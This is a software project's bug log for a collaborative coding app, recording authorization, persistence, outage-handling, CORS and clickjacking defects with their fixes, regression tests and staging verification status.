**Component:** `apps/api/src/middleware/auth.ts`, `routes/runtimeWs.ts`, `routes/workspaceWs.ts`, `routes/agentHistory.ts`, `services/projectService.ts`, `services/agentHistoryService.ts`, `services/auditService.ts`, `middleware/audit.ts`

### Description

- `auth.ts` and `runtimeWs.ts` fell back to `'dev-secret-key-change-in-prod'` when JWT secrets were unset in non-dev environments.
- `workspaceWs.ts` validated JWT identity only when Supabase introspection env vars were configured and did not verify workspace/project membership before forwarding upgrades to `WorkspaceRoom`.
- `agentHistory.ts` did not check workspace/project membership for `wsId` or `taskId` across its routes.
- `auditService.ts` stored events in an in-memory array rather than persisting to PostgreSQL `public.audit_logs`.

### Fix & Regression Test

1. **Fail-Closed JWT Secret Resolution (`auth.ts`, `runtimeWs.ts`, `workspaceWs.ts`):** Added `RUNTIME_JWT_SECRET`/`NODE_ENV` bindings and shared `isDevOrTestEnvironment()` + `resolveJwtSecret()` + `verifyAuthToken()` helpers that allow the dev fallback secret only in explicit `development`/`dev`/`test` environments and return `500` otherwise.
2. **Workspace/Project Membership RBAC (`projectService.ts`, `agentHistoryService.ts`, `workspaceWs.ts`, `agentHistory.ts`):** Added `checkWorkspaceMembership()` to `IProjectService` and `getTaskWorkspaceId()` to `IAgentHistoryService`; enforced identity verification and workspace membership in `workspaceWs.ts` (`401`/`400`/`404`/`403`) prior to WebSocket upgrade/DO forwarding, and enforced membership + non-viewer write checks across all 9 `agentHistory.ts` routes.
3. **PostgreSQL Audit Persistence (`auditService.ts`, `middleware/audit.ts`):** Implemented `IAuditService` with `SupabaseAuditService` (resolving `users.auth_user_id -> users.id`, UUID-guarding `project_id`/`workspace_id`, and falling back to `InMemoryAuditService` on `PGRST205`) and updated `auditMiddleware` to await `getAuditService(c.env).logEvent(...)` with non-fatal structured error logging.
4. **Verification:** Added/updated tests in `apps/api/tests/auth.test.ts`, `runtimeWs.test.ts`, `workspaceWs.test.ts`, `collaboration/durableObject.test.ts`, `agentHistory.test.ts`, `supabaseProjectService.test.ts`, and `audit.test.ts`. Verified via `pnpm --filter @co-vibe/api test` (`10` files, `81` tests passed), `pnpm test` (`57` files, `378` tests passed; 3 live Docker container tests skipped without Docker daemon), `pnpm typecheck`, `pnpm lint`, and `pnpm build`.

---

## BUG-021 — Placeholder Playwright E2E Spec (`TASK-040`)

**Status:** **FIXED** (2026-11-30 — Implemented in `TASK-059`; live execution requires running staging/dev services)  
**Severity:** S2 (Medium)  
**Component:** `tests/e2e/workspace.spec.ts`, `tests/e2e/playwright.config.ts`

### Description

All 8 `test.step` blocks in `tests/e2e/workspace.spec.ts` had commented-out assertions ending in `expect(true).toBe(true);`, while `docs/task.md` previously marked `TASK-040` as `DONE`.

### Fix & Verification

1. **Dynamic Target URL (`tests/e2e/playwright.config.ts`):** Updated `use.baseURL` to `process.env.E2E_BASE_URL || 'http://localhost:5173'` so Playwright targets either local dev or staging cleanly.
2. **Real E2E Assertions (`tests/e2e/workspace.spec.ts`, `tests/e2e/tsconfig.json`):** Replaced all placeholder `expect(true).toBe(true)` steps with executable Playwright assertions matching `apps/web/src/` UI components and test IDs: authentication (`E2E_USER_EMAIL`/`E2E_USER_PASSWORD` or active session), project creation in `ProjectsPage`/`CreateProjectModal`, `TopBar` runtime health/pairing status, `FileTree` file creation + `.monaco-editor` mount, two-context (`browser.newContext()`) concurrent Yjs convergence, and `AgentPanel` timeline + `DiffReviewModal` accept/reject flow.
3. **Verification:** Verified static typechecking via `pnpm exec tsc -p tests/e2e/tsconfig.json --noEmit` and spec discovery via `pnpm exec playwright test -c tests/e2e/playwright.config.ts --list` (live execution against staging/local services remains gated on provisioned `E2E_BASE_URL` / Supabase / Worker / Runtime services).

---

## BUG-022 — Change-set acceptance reported success without an applied patch

- **Status:** Fixed in Worker and runtime acceptance paths (2026-12-01)
- **Severity:** S1 (High correctness impact)
- **Component:** Worker change-set route, runtime HTTP and change-set RPC

A connected project member could see a change set reported as accepted while the workspace runtime was offline. An unconfirmed runtime reply also became a Worker acceptance. The daemon returned success for an unknown local proposal or absent RPC apply material. The result was an incorrect review outcome even though no file was changed.

The Worker now returns 503 when the runtime is offline and 502 when it cannot confirm an outcome. The record stays pending in both cases. Runtime HTTP returns 404 for an unknown proposal. RPC returns a structured unavailable result when it has no applicable change set. Regression assertions cover these outcomes in the API, pairing, and runtime RPC suites. Serialization, durable retries and local-to-Worker status reconciliation remain listed in the audit roadmap.

### Open findings from the same audit

| Finding                                   | Severity | Observed behavior                                                                                                                         | Tracking                                                                         |
| ----------------------------------------- | -------- | ----------------------------------------------------------------------------------------------------------------------------------------- | -------------------------------------------------------------------------------- |
| Runtime and room scope                    | High     | Runtime scope can depend on a request header, RPC responses omit sender checks, and room writes lack an enforced viewer restriction.      | TASK-061 and SEC-01 to SEC-03 and SEC-05 in [audit](audit.md#176-security-audit) |
| Agent approval and timeout                | High     | The main agent proceeds to the tool registry without an approval input. A registry timeout can settle the response before the tool exits. | TASK-062 and SEC-04 in [audit](audit.md#176-security-audit)                      |
| Change-set outcome after restart or retry | High     | The local pending map is ephemeral. The runtime apply and Worker status write occur as separate operations.                               | TASK-062 and §17.11 in [audit](audit.md#1711-remaining-bugs-and-limitations)     |
| Monaco download on login                  | Medium   | Headless Chromium requested the Monaco vendor script and stylesheet while rendering the public login page.                                | P2 browser profiling in [audit](audit.md#1712-prioritized-roadmap)               |

## BUG-023 — Opening a project could create a workspace after an unsuccessful list request

**Fixed locally on 2026-12-16.** The dashboard used an empty fallback for failed and malformed workspace-list responses. An owner/editor opening a project could consequently send a create request. The resolver now requires a successful list with a valid empty array before creation. A nonempty list with no usable UUID leaves resolution pending. Three regressions cover a service error, a missing array and a nonempty invalid list. All failed before the fix and passed afterward. Concurrent first opens were a separate question. They are now BUG-049.

## BUG-024 — Dashboard project cache carries data across accounts on a shared browser

**Fixed locally on 2026-12-22, high privacy impact.** The original defect stored project cards and join codes in one unowned `co_vibe_projects_cache` localStorage entry, read before list retrieval and on service failure. Sign-out did not remove it, and direct account changes could retain the previous dashboard's state.

The dashboard now uses an authenticated, account-keyed cache in sessionStorage for the current tab. Auth transitions purge old-account project and recent-project keys and the unowned legacy entry. Scope handles prevent delayed list, create, join and open operations from publishing after account changes. Only owner cards retain join codes. Authorization failures clear the snapshot, an authoritative empty list replaces it, and both the request and project-list response disable HTTP caching. Same-account offline access remains available while the authenticated tab session is valid, including reloads.

The mandatory Chromium acceptance scenario passed against the production build using two distinct local signed fixture identities, the actual Supabase client and the real Hono project-list authorization middleware and in-memory service. User A's project and code were cached, survived a same-account offline reload, and were removed on sign-out. User B's pending and forced-failure states contained zero A cards, code controls or project/code values in browser storage, including checks during DOM changes and across all dashboard project views. B retrieved its own project on retry, A retrieved its project after signing back in, and an SDK identity event switched directly to B without a page reload. All ten focused cache-isolation tests and 16 project API tests passed. The hosted staging release scenario remains separate.

The December 1 runtime/room row above is historical. Scoped local grants, RPC sender checks and viewer restrictions have since been implemented and tested. TASK-061 remains blocked on live Worker cross-request RPC ownership. [Current audit](audit.md#186-security)

Two more rows changed with TASK-062, locally only: a tool that passes its time limit is now stopped, and a change-set outcome survives a restart. The missing approval input is still open.

### Task 13 hosted integration evidence

The mandatory same-browser acceptance also passed using actual hosted Supabase Auth and PostgreSQL, a local Wrangler Worker, and disposable A/B identities. The hosted project rows were confirmed, A's join code and cached card were removed on logout, B's project-list failure produced the intended error, and an observer recorded zero A-data exposures in the DOM or browser storage. B's direct database query for A's exact fixture row and the anonymous query returned zero rows. A reauthenticated successfully. All fixture accounts were removed and their project rows were confirmed deleted. A deployed staging Worker is still outside this verification environment.

## BUG-025 — Previously paired runtime grant retained access after a membership downgrade

**Severity:** S1 (High)

**Component:** Worker runtime pairing and WebSocket authorization, runtime local grant handling.

**Observed:** Two actual hosted accounts paired with the same local runtime. After B's membership was downgraded from editor to viewer, the previously issued local grant still returned HTTP 200 for protected workspace files. A new pairing attempt was correctly rejected.

**Fix:** The Worker-signed runtime grant now includes the account that paired it. Protected runtime HTTP requests recheck current write membership through the Worker; revoked grants are discarded and an unavailable authorization service fails closed. Runtime WebSocket registration and heartbeat also recheck membership. Existing running processes retain their existing cancellation/lifetime behavior. Worker and runtime require a coordinated release and re-pairing. See the [Task 13 release-readiness report](release-readiness-task13.md) for current acceptance results and deployment status.

**Hosted retest:** B's previous grant returned HTTP 403 after the membership downgrade, a replay returned 401, and a new Worker runtime registration with B's grant returned 403. A retained protected access. The scoped runtime defect is fixed in the tested development environment.

## BUG-026 — An already-open collaboration socket retains its former editing role

**Status:** VERIFIED ON STAGING, 2026-12-26. Implemented by TASK-064. The hosted tests passed in gate 6, the latency in [gate 8](staging/gate-8-report.md), and two computers in two networks in [gate 7](staging/gate-7-report.md). A database outage was tested locally only, which the owner accepted.

**Severity:** S1 (High)

**Component:** `apps/api/src/routes/workspaceWs.ts`, `apps/api/src/durable-objects/WorkspaceRoom.ts`.

A real hosted editor account joined a workspace and delivered a synthetic Yjs update. After its hosted membership was downgraded to viewer, its existing room socket successfully delivered another update to the owner's client. A new viewer socket could not deliver a write. `workspaceWs.ts` checks membership on upgrade, while `WorkspaceRoom` serializes only the role and authorizes subsequent frames from that snapshot. The room has no authoritative account-bound invalidation mechanism for existing connections.

The new `hosted room denies document writes from a connection opened before role downgrade` regression reproduces this on real hosted Auth and the local Durable Object. No production records were used. A coordinated active-session revocation design is required to enforce changes for senders and recipients while preserving the approved collaboration latency. Production release remains blocked.

**Release-blocker audit, 2026-12-23.** The defect is wider than first recorded. A local `wrangler dev` reproduction with synthetic users showed that a downgraded editor's write reached the owner, was persisted and triggered no membership query. A member who had been removed entirely could still write and still received the owner's later edits. No API changes or removes a role, so a notification sent from an API route cannot be the only remedy. A design was proposed on 2026-12-23 and approved.

**Implementation, TASK-064, 2026-12-23.** Sockets now store the verified user and workspace, never a role. The room checks current membership in the database for every batch of writes, document requests and joins, in a query that starts after the batch arrived. Denied writes are not applied, saved or sent. Removed members and stale editors are closed with 4403. An unavailable database closes only the waiting sockets, with the retryable code 1013. The ordering rule is in [ADR-015](architecture.md).

The unchanged hosted regression fails on commit `6997de0` and passes on this change when both run against a local Worker, a Supabase stand-in and real PostgreSQL.

**Hosted acceptance, 2026-12-23.** The same unchanged test passed against the hosted development Supabase project with a local Worker. The editor's first write arrived, and its write after the downgrade did not. The fixture accounts and project were confirmed deleted. Close this bug only after authorization overhead is measured below 300 ms p95 in dedicated staging and the acceptance tests pass on a deployed Worker.

**Acceptance tests, TASK-067, 2026-12-23.** `hosted-member-removal.spec.ts` removes an editor while they type. Its local rehearsal passes on Cloudflare's local engine, and so do simulated outages. It has not run on staging. The [load-test design](staging/load-test-design.md) also names a risk to check first: under constant editing the room may reach Cloudflare's limit of requests for one invocation, which would disconnect everyone. This has not been observed.

**Second audit, 2026-12-24.** Every path that uses a role was traced again: the connection, joins, document requests, writes, updates sent to others, presence, the 30-second check, and the runtime's pairing, connection and requests. None of them decides about a document or a runtime request with an earlier role. Presence, which is only who is online and where their cursor is, may use a check that is up to five seconds old, as ADR-015 allows. No product code changed. New tests cover several tabs, different roles in one batch, a role change during a check, switching the workspace, invented identities, and a runtime after a demotion. With the old flaw put back, where a room remembers the first role, 3 of the 6 new tests with the real local Worker and 17 of the 34 room unit tests fail. The status does not change: staging must still show the p95 and pass the acceptance tests.

**Load test ready, 2026-12-25.** `pnpm staging:load` measures the time from an edit to its first delivery, which contains the whole permission check. It is tested locally and has not run on staging. The live collaboration code did not change. See the [design](staging/load-test-design.md#12-what-is-built) and [gate 8](staging/gate-7-to-10-plan.md#gate-8-bug-026-under-load). The bug stays open.

**Staging latency, 2026-12-26.** [Gate 8](staging/gate-8-report.md) passed with `13e1d90`: at most 210 ms with 5 people and at most 205 ms with 20, as the p95 of the worst run. All 135,180 edits of these runs were delivered and saved. Rooms are now created near the database.

**Database outage, accepted on 2026-12-26.** The owner accepts controlled local outage tests, because an outage on staging would stop it for everybody. They ran again that day with the fix for BUG-054, and all passed. `memberRemoval.test.ts` uses the real Worker and room with a simulated database, and `roomAuthorization.test.ts` and `outage.test.ts` cover the single parts:

- No edit, document or new connection is allowed while the membership cannot be read. An edit is neither shown to others nor saved.
- After about five seconds the waiting person gets 1013, "try again later", never "access removed". A new connection gets 503.
- After the outage, edits that were kept in the browser are saved. The edit of a person who was removed during it is refused.

**Remaining limit.** This was never shown with a real outage of the hosted database. Real failures may be slower or partial, and an outage of the whole region was not tested.

## BUG-027 — Database and authentication outages are reported as access denials, missing records or empty lists

**Status:** Fixed locally on 2026-12-23. Not verified on a deployed Worker.

**Severity:** S1 (High)

**Component:** `apps/api` project, history and authentication services, Worker runtime routes, runtime pairing.

Service methods treated a query error the same as an empty result. During a database outage an authorized member received 403 or 404. `POST /api/v1/runtime/pairing/validate` returned 403 instead of its documented 503, and the daemon discards a pairing on 403. Workspace and project lists returned an empty success, which is the condition the dashboard uses before creating a workspace or replacing its cached list. A failed heartbeat check closed the runtime socket with code 1008, which the daemon treats as permanent. An unreachable token-verification service returned 401.

No case granted access. The harm is lost pairings, misleading denials and a possible duplicate workspace.

**Fix.** Services raise `ServiceUnavailableError` when a query fails, and one error handler in `apps/api/src/index.ts` returns 503 with `Cache-Control: no-store` and no internal detail. Unreachable signing keys and token verification also return 503. Confirmed results keep 401, 403 and 404. When tables are missing, the in-memory fallback answers only for workspaces it holds. A heartbeat that cannot be authorized closes with 1013, so the daemon reconnects. Confirmed revocation still closes with 1008.

**Evidence.** `apps/api/tests/outage.test.ts` fails each lookup on 13 routes with both an HTTP 500 and a network error, using the real Supabase client over a stubbed HTTP boundary. A local `wrangler dev` run confirmed 503 with CORS headers, close code 1013, 204 after recovery and 403 after removal.

**Remaining.** A failed insert returns 500. Agent-history and branch-name writes still ignore some database errors. The history writes belong to TASK-062.

## BUG-028 — Uppercase and lowercase forms of one workspace UUID open separate rooms and documents

**Status:** Fixed locally on 2026-12-23. Not verified on a deployed Worker.

**Severity:** S1 (High)

**Component:** `apps/api/src/routes/workspaceWs.ts`, runtime bridge and client workspace references.

PostgreSQL compares UUIDs without case, so both spellings pass authorization. `workspaceWs.ts` then named the Durable Object from the raw URL value. Two members using different spellings were each authorized but edited different documents. Reproduced locally on 2026-12-23. The database always returns lowercase IDs, so normal navigation does not trigger it.

**Fix.** `packages/protocol/src/workspaceId.ts` holds the only canonical form. HTTP routes, room upgrades, runtime pairing, RPC, runtime headers and the IDE shell use it before the ID becomes a key. Only exact UUIDs are lowercased. Malformed values pass through unchanged and are rejected. Pairing exchange now rejects a non-UUID workspace before it names a Durable Object.

**Evidence.** `apps/api/tests/workspaceIdentity.test.ts` checks one room, one document and one runtime across three spellings, and nine malformed forms. The local `wrangler dev` reproduction that failed before the fix now sees the existing document.

**Rollout.** Content in a room previously opened through a hand-typed uppercase URL is not merged into the canonical room.

## BUG-029 — Room documents above the hosted Durable Object value limit stop being saved, with only a server log

**Status:** VERIFIED ON STAGING in [gate 7](staging/gate-7-report.md), 2026-12-26. Before: Fixed locally, staging pending. Not deployed.

**Severity:** S1 (High), potential loss of shared edits.

**Component:** `apps/api/src/durable-objects/WorkspaceRoom.ts`.

The room stored the complete document as one value under `docState`. Cloudflare documents a 128 KiB value limit for key-value-backed Durable Objects, which is what `wrangler.toml` requests, and [8 MB for SQLite-backed ones](https://developers.cloudflare.com/durable-objects/platform/limits/). A failed save is caught and logged. Collaborators keep editing without any sign that the server copy is stale.

**Layer.** The limit is Durable Object storage. Local runs with documents from 128 KiB to 2.5 MB were delivered to peers, kept the socket open and survived a restart on both storage types, so application validation, Worker handling, WebSocket transport and Yjs encoding are not the cause. PostgreSQL does not store room documents. Local workerd does not enforce the hosted limit, so the hosted failure itself has not been observed.

**First change, TASK-064.** The room logs the size and error without content, and sends collaborators a save-status message. The IDE shows a persistent notice until a save succeeds. New collaborators receive the current status. The last saved copy is kept.

**Evidence at that time.** `apps/api/tests/collaboration/roomPersistence.test.ts` applies the documented limit at the storage boundary. 131,072 bytes saves, and 131,073 bytes warns everyone and is lost on restart.

**Local engine, TASK-067, before the fix.** The installed local engine applies no limit to key-value storage. Its SQLite storage saved 4,100,029 bytes and refused 4,250,028 bytes. Neither figure describes Cloudflare. `hosted-large-documents.spec.ts` will measure the real limit of staging, which uses SQLite. That result will not apply to production, which uses key-value storage.

**Fix, 2026-12-24.** `apps/api/src/durable-objects/roomDocument.ts`. The storage type and the deployment configuration stay the same.

- A document of at most 120,000 bytes is saved as one value, exactly as before.
- A larger one is saved in parts of 120,000 bytes with an index, in one storage transaction. So all of it is saved, or nothing.
- When a document becomes small again, the parts are deleted in the same transaction.
- If a part is missing or has the wrong size, the room does not open. It never continues with an incomplete document, which it would then save over the rest.
- The maximum is 7,680,000 bytes. Above it, and after any other failed save, people still see the warning, and the last saved copy stays.

**Regression tests.** 12 tests of the room failed before the fix. They cover sizes around both limits, growing and shrinking, documents from before the change, a storage failure in the middle of a save, and damaged parts. In the local engine, documents from 1,000 to 600,000 characters survive a restart after every change, with both storage types and with 131,072 bytes as the limit for each value. The largest saved document there had 6,900,029 bytes.

**Limits.**

- The local engine does not enforce the hosted limit for a value, so the test applies it. Hosted storage is not tested. `hosted-large-documents.spec.ts` is ready for staging, which uses SQLite. Production uses key-value storage and needs its own check.
- Every save writes the whole document, as before. A large document therefore costs more storage writes for each edit.
- After a rollback, an older Worker reads only the last copy that fitted into one value. The parts stay, and the new version merges both again.

## BUG-030 — The Worker reports success for database writes that failed

**Status:** VERIFIED ON STAGING, 2026-12-25, with `d6a74e7`: all 11 hosted tests passed ([report](staging/gate-6j-report.md)). Not proven for production.

**Severity:** S1 (High). Work is lost while the person is told that it was saved.

**Component:** `apps/api/src/services/agentHistoryService.ts`, `projectService.ts`, the routes that use them, and the agent panel.

### Root-cause map

The database client returns an error, it does not throw one. Most writes below ignored that error, or ignored that no row matched. Agent tools run in the local runtime, and the browser relays their events to the Worker.

| Write                     | Website request                              | Service method          | Defect before the fix                                                                                              | What the person saw                              |
| ------------------------- | -------------------------------------------- | ----------------------- | ------------------------------------------------------------------------------------------------------------------ | ------------------------------------------------ |
| Start a task              | `POST /workspaces/:id/agent/tasks`           | `createTask`            | Errors for the run and the first message ignored                                                                   | Started. A task without a run or message remains |
| Agent message             | `POST /agent/tasks/:id/conversations`        | `addConversation`       | Error ignored. A new ID per request, so a retry duplicates it                                                      | Saved                                            |
| Tool call                 | `POST …/runs/:runId/progress`                | `recordProgressEvent`   | Error ignored. Start and result are separate rows, so an unfinished call looks the same as a finished one          | Saved                                            |
| Proposed change           | Same, with `diffData`, or `POST …/changeset` | `saveChangeSet`         | Error ignored and an ID returned. The task then became `awaiting_review`                                           | A saved change waiting for approval              |
| Completion                | Same, with `SUCCESS` or `FAILED`             | `recordProgressEvent`   | Task marked `completed` **before** its final message was saved                                                     | Completed                                        |
| Task and run status       | `PATCH /agent/tasks/:id/status`              | `updateTaskStatus`      | Errors and unmatched rows ignored. Any late request overwrote a newer status                                       | Saved                                            |
| Review decision           | `POST /changesets/:id/accept` or `reject`    | `updateChangeSetStatus` | Error ignored after the files had changed. A repeated accept was sent to the runtime again and saved as a conflict | Accepted, still pending in the database          |
| Branch name               | `POST /workspaces/:id/branch` or `clone`     | `updateWorkspaceBranch` | Error, unmatched row and invalid ID ignored after Git had switched                                                 | Success                                          |
| Project and its owner     | `POST /projects`                             | `createProject`         | Failure reported, but a project without an owner remained                                                          | Error, then a second project on retry            |
| Any write after the first | The panel's save queue                       | `AgentPanel.tsx`        | One failure dropped every later write, with no retry                                                               | A general notice                                 |
| Follow-up messages        | Progress for a new run ID                    | None                    | The run was never registered, so the database refused every tool call and proposed change of that run              | Saved                                            |

A related gap: the Worker did not check that a run belonged to the task in the address, so a member could attach records to a run of another task.

### Fix, in TASK-068

**What an answer means.** `assertWritten` in `serviceErrors.ts` is the one place that classifies a failed write. Database wording stays in the server log.

| Outcome                      | HTTP | Code              | Meaning for the caller                                |
| ---------------------------- | ---- | ----------------- | ----------------------------------------------------- |
| Value not accepted           | 400  | `WRITE_REFUSED`   | Repeating it cannot help                              |
| Contradicts what is saved    | 409  | `WRITE_CONFLICT`  | The saved record stays                                |
| Database unavailable         | 503  | `WRITE_NOT_SAVED` | Nothing was saved. Repeat it                          |
| No answer, or 5 s time limit | 504  | `WRITE_UNKNOWN`   | It may have been saved. Repeating it is safe with IDs |
| Only a part was saved        | 500  | `WRITE_PARTIAL`   | The message says which part                           |
| No permission                | 403  | None              | Unchanged. It is decided before anything is written   |

- **Repeating a request.** The website chooses the ID of each task, run, message and tool call before the first request. The Worker uses it as the primary key, so a repeated request finds its own row. The same ID with different content is refused. These request fields are optional, and older requests still work.
- **Tool calls.** One row per call. It is saved when the tool starts and completed when the tool returns. A row without a result means that the result is unknown. The website never starts the agent again because of a failed save, and the runtime refuses to start the same run twice.
- **Completion.** The final message is saved first, then the result of the run, then the status of the task. If one step fails, the task is not completed, and repeating the request continues.
- **Status order.** Only the newest run sets the status of a task, and only until it has ended. The update applies only if the task did not change since it was read. Otherwise it is decided again.
- **Proposed changes.** A task waits for review only if a pending change is saved. An accepted change is never overwritten by another decision.
- **Decisions.** If the files changed but the decision was not saved, the answer is a failure with `applied: true`. Accepting again saves the decision. The runtime remembers what it applied and does not apply it twice.
- **Branch names.** Git keeps the branch it switched to. The answer is `BRANCH_NOT_SAVED` and names the branch.
- **Partly created tasks and projects** are removed by their exact ID. If that also fails, the answer says so.
- **Website.** Writes are sent in order and repeated after 1 s and 3 s. Nothing is sent after a missing record. The notice says so, and the next message in that conversation tries to save the rest.

### Evidence

Local only: see [TASK-068 verification](testing.md#task-068-verification--2026-12-23). The database was a fake, so constraints, triggers and joined queries still need the staging check in `hosted-failed-writes.spec.ts`.

### Remaining limits

- Fixed locally by TASK-062: a restarted runtime forgot which changes it had applied, and the server did not record a decision that the website sent directly to the runtime.
- Unsaved history is kept in the open page only. Closing the page loses the unsaved part on the server. The local copy stays.
- Fixed locally by BUG-037: on a hosted site the browser blocked the final status of an interrupted or reviewed task.
- Creating a workspace and joining a project report a failure correctly, but a repeated request after a lost answer can create a second workspace.

## BUG-031 — CI fails on `main` because Git fixtures need a global Git identity

**Status:** Fixed on 2026-12-23. Confirmed by GitHub on the pull request and on `main`.

**Severity:** S2 (Medium). The coverage gate and everything after it stopped working.

**Component:** `packages/git/tests/gitManager.test.ts` and `worktree.test.ts`.

The fixtures create a commit without setting an author. Developer computers have a global Git identity and clean runners do not, so eight tests fail with "Author identity unknown". The last twelve or more runs on `main` failed at **Run Vitest with Coverage**. The four most recent were checked in detail, and formatting had passed in each.

**Evidence.** The job log needs a sign-in, so the cause comes from reproduction. The failing commit `fd24335` passed all 593 tests here, with coverage above every threshold (85.53% lines, 81.71% branches). The same commit with no Git identity failed exactly these eight tests.

**Fix.** Each fixture repository sets its own identity. All 12 tests in the package pass without a global one. CI passed every step, including coverage and the migration rehearsal, on `d14c383` and on the merge commit `3a902c0`.

## BUG-032 — Pairing a second member's runtime disconnects the first and can receive the first member's Git and changeset requests

**Status:** Fixed locally on 2026-12-23. TASK-061 is fixed locally too, and kept this rule: each user's runtime has its own Durable Object.

**Severity:** S1 (High), changes on another person's computer.

**Component:** `apps/api/src/services/runtimeBridge.ts`, Git and changeset routes.

The Worker kept one runtime per workspace. A second member's runtime closed the first with a final code, and later requests from anyone went to the newest runtime. TASK-061 hid this, because bridged requests fail on a real Worker.

**Fix.** Connections belong to a workspace and the user in the signed grant. A request goes only to its sender's runtime. Without one, it gets the existing 503. The same user can still replace their own runtime.

**Behavior change.** A viewer, who cannot pair a runtime, now gets the offline response from the Worker's Git status and diff routes.

**Evidence.** `apps/api/tests/runtimeOwnership.test.ts`.

**Remaining.** A member without a runtime can still record a rejection through the Worker. It changes no files. The runtime that made the proposal is not told, but since TASK-062 the Worker refuses to apply a rejected change, and the website no longer sends decisions directly to the runtime.

## BUG-033 — A Worker without a working database serves from memory and reports healthy

**Status:** Fixed locally on 2026-12-23.

**Severity:** S1 (High), lost data behind a healthy report.

**Component:** Worker services and health route.

With missing database settings or tables, services used memory in every environment, and health always returned `ok`.

**Fix.** Memory works only in development and tests. Elsewhere the Worker checks its settings before every route, and health checks all required tables. The rules and responses are in [the staging architecture](staging/architecture.md#worker-self-check).

**Evidence.** `apps/api/tests/environmentCheck.test.ts`. In local `wrangler dev`, the staging file without secrets returned 503 on every route tried and `down` from health. Valid settings with an unreachable database returned `degraded`. The deployed staging Worker reported `ok` with its real database on 2026-12-23. The failure reports have not been tried there.

## BUG-034 — Migrations fail or lock the Worker out on a new Supabase project

**Status:** Fixed on 2026-12-23. All ten migrations applied on the new hosted staging project that day.

**Severity:** S1 (High), blocks staging.

**Component:** `scripts/migrate.ts`, `infrastructure/db/migrations`.

New projects do not allow tables in the `auth` schema and no longer grant table access automatically. Migration 001 creates `auth.users`, and no migration granted access to the Worker.

**Fix.** The runner leaves out that one block when `auth.users` already exists. File 001 is unchanged. Migration 010 grants access to the Worker's role and removes it from public roles. Each migration and its record now commit together.

**Evidence.** `pnpm db:rehearse` passed on 2026-12-23 on a throwaway PostgreSQL 17. The unchanged 001 file was refused under Supabase-like limits, and the runner then applied all ten migrations. It also applied them on plain PostgreSQL without the Supabase roles. A second run changed nothing.

**Remaining.** The rehearsal and staging both started from empty databases, so bringing the development project from 007 to 010 has not been rehearsed. That run also needs approval.

## BUG-035 — Deployment, migration and hosted-test commands reach production or development by default

**Status:** Fixed locally on 2026-12-23.

**Severity:** S1 (High)

**Component:** `scripts/`, `tests/e2e`, `.github/workflows/ci.yml`.

`deploy:api` always targeted the production-named Worker. `deploy:web` built with development settings. `db:migrate` used the root `.env` without asking. `verify:staging` passed when checks were skipped. Hosted tests used any project they were given. CI could run browser tests against any address after a push to `main`.

**Fix.** Each command needs a named environment and an exact match with the staging manifest or a typed development reference. Production is always refused. See the [command table](staging/deployment-runbook.md#commands).

**Evidence.** `scripts/staging.test.ts` and `scripts/migrate.test.ts`. On 2026-12-23 the migration, Worker and site commands also ran against staging and reached the intended project and account.

## BUG-036 — Other sites can embed the web app in a frame

**Status:** VERIFIED ON STAGING, 2026-12-26, with `13e1d90`: both headers are sent, and a local page that shows the site in a frame stayed empty.

**Severity:** S3 (Low). The attack needs a signed-in user to visit a hostile page and click on it, and most current browsers would show it signed out.

**Component:** `apps/web/public`, Cloudflare Pages.

The site sent neither `X-Frame-Options` nor a `frame-ancestors` policy. Another site could place Co-Vibe in an invisible frame and trick someone into clicking its buttons, such as an approval. Current browsers usually separate storage for embedded sites, so the framed page would be signed out. That lowers the risk but is not a control.

**Evidence.** Response headers of the staging site on 2026-12-23. No attack was tried there.

**Reproduced locally, 2026-12-24.** The local version of Cloudflare Pages served a small page with the `_redirects` of the app. In Chromium, a page of another origin showed it in a frame, with its button.

**Fix.** `apps/web/public/_headers` sends `Content-Security-Policy: frame-ancestors 'none'` and `X-Frame-Options: DENY` for every address. The development server sends the same headers.

**Regression tests.**

- `tests/acceptance/local/siteHeaders.test.ts` checks the headers with the local version of Cloudflare Pages. It fails without the file.
- `tests/e2e/embedding.spec.ts` shows in Chromium that another site cannot frame the app. The HTML preview, which is a frame inside the app, still works in `preview-experience.spec.ts`.

**Limits.** The deployed staging site sends the headers only after its next deployment. Check them there.

## BUG-037 — The website cannot save the status of an agent task

**Status:** VERIFIED ON STAGING in [gate 7](staging/gate-7-report.md), 2026-12-26. Before: Fixed locally on 2026-12-24, staging pending. Not deployed. Found on 2026-12-23 in TASK-067.

**Severity:** S2 (Medium). A finished or failed task keeps its earlier status on the server.

**Component:** CORS settings in `apps/api/src/index.ts`.

`AgentPanel.tsx` sends `PATCH /api/v1/agent/tasks/:id/status`. The website and the Worker have different addresses, so the browser first asks which methods are allowed. The Worker's list contains `GET`, `POST`, `PUT`, `DELETE` and `OPTIONS`, but not `PATCH`. The browser therefore does not send the request.

**Evidence.** `tests/acceptance/local/failedWrites.test.ts` sends the browser's question to the real Worker code and checks the answer. It was not tried in a browser or on staging.

**A second defect behind it.** Allowing the request alone would not have been safe. The Worker checked only that the sender may edit the workspace. Any editor could therefore report progress, a result, a change or a status for a run on another person's computer, and a new message ended the unfinished run of somebody else.

**Fix.**

- `PATCH` is allowed, for the configured websites only. A test compares the list with the methods of all routes.
- Only the person who started a run can report about it. Others get 403 `NOT_YOUR_RUN`, on every route that writes about a run. Runs from before migration 011 name nobody, so any editor may still complete them.
- A message with a run is refused with 409 `RUN_IN_PROGRESS` while another member's run is unfinished in the same conversation. The website shows the reason, keeps the text and starts nothing.
- What was already right did not change: the allowed statuses, the first result wins, a report about an older run changes nothing, and a failed or unconfirmed write is never reported as saved.

**Evidence.** `tests/acceptance/local/taskStatus.test.ts` has 23 tests against the real Worker in the local engine, with a fake database and the browser's rules for requests between websites. The former expected failure in `failedWrites.test.ts` is now a normal passing test. [Results](testing.md#bug-037-verification--2026-12-24).

**Limits.** It was not tried in a browser or on staging. If a member never returns to an unfinished run, the others need a new conversation, because nobody else can say how that run went.

## BUG-038 — A collaboration room does not answer a client that closes its connection

**Status:** VERIFIED ON STAGING in [gate 7](staging/gate-7-report.md) with `f8caa8c`, 2026-12-26. Found on 2026-12-23 in TASK-067.

**Severity:** S3 (Low). No data is affected. The client waits for its own timeout.

**Component:** `webSocketClose` in `apps/api/src/durable-objects/WorkspaceRoom.ts`.

The room answered a close message only while the connection still counted as open, which is no longer true at that moment.

**Reproduced locally, 2026-12-24.** On the local engine, Node's client waited 10 seconds. It then reported code 1006, as for a lost connection.

**Fix.** The room always answers, with the code of the client. Codes that must not be sent are answered with 1000, as the runtime connection already did. Edits that the client sent just before are still checked, saved and shared.

